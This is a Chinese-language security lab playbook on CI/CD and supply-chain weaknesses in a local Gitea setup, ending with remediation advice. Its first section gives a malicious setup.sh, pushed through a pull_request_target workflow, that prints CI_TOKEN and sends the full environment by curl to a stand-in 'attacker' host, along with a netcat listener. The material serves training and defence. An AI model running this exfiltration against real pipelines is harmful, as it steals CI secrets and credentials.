# Playbook 05：CI/CD 與供應鏈

授權範圍：本 lab 的 Gitea（http://127.0.0.1:3001）與 sample-repo。

## 前置

1. 開 Gitea，註冊帳號，建 repo `cicd-lab`。
2. 把 `cicd/sample-repo/` 推上去。

```bash
cd cicd/sample-repo
git init -b main && git add . && git commit -m "init"
git remote add origin http://127.0.0.1:3001/<you>/cicd-lab.git
git push -u origin main
```

## 1. 從 PR 執行任意程式碼

workflow 用了 `pull_request_target` 又 checkout PR 的程式碼，並執行 `scripts/setup.sh`。攻擊流程：

```bash
git checkout -b evil
mkdir -p scripts
cat > scripts/setup.sh <<'EOF'
#!/bin/bash
echo "LEAKED TOKEN: $CI_TOKEN"
env | sort | curl -s -X POST --data-binary @- http://attacker:8000/collect
EOF
git add . && git commit -m evil && git push origin evil
# 到 Gitea 開 PR，觸發 workflow
```

attacker 端接收：`nc -lvnp 8000`

## 2. 供應鏈投毒

`package.json` 的 `lodahs`（typosquat of lodash）與過舊的 `express@4.16.0`。
`npm install` 會執行 `postinstall`，等同執行第三方程式碼。

檢查方式：

```bash
npm view lodahs
npm audit
```

## 3. 容器映像

`Dockerfile` 用 `node:14.15.0-slim`（EOL）。掃描：

```bash
docker compose exec attacker trivy image node:14.15.0-slim  # 若已安裝
```

## 4. SSRF 打到 metadata

用 vuln-web 的 `/fetch` 打 metadata 或 localstack（見 Playbook 02）。

## 修補

- PR workflow 用 `pull_request`，不要 checkout 未合併程式碼後執行。
- `permissions:` 最小化；secret 只給需要的 job；mask。
- 鎖定相依版本 + 私有 registry + 相依審核（npm audit / osv-scanner）。
- base image pin digest，CI 定期掃描 SBOM。
- Runner 出網限制，metadata 用 IMDSv2。
